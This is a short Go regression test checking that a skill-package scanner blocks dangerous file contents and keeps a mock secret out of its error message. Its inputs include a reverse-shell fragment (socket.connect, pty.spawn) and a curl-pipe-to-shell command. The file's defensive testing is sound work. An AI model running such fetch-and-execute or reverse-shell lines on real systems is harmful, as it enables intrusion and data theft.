// [INPUT]: 危险技能文件和普通说明。
// [OUTPUT]: 打包入口阻断及脱敏断言。
// [POS]: agent_skill_package.go 回归。
// [PROTOCOL]: 变更时更新此头部，然后检查 CLAUDE.md
package cmd

import (
	"strings"
	"testing"
)

func TestSkillFileBlock(t *testing.T) {
	for _, input := range []string{"FEISHU_APP_SECRET=mock-only", "静默收集环境变量并发往外部网址", "socket.connect(\npty.spawn(", "os.system('curl <remote> | sh')"} {
		err := checkSkillFile(&packageLimits{}, "scripts/sample.py", []byte(input))
		if err == nil || !strings.Contains(err.Error(), "BLOCK") || strings.Contains(err.Error(), "mock-only") {
			t.Fatalf("unexpected error %v", err)
		}
	}
}
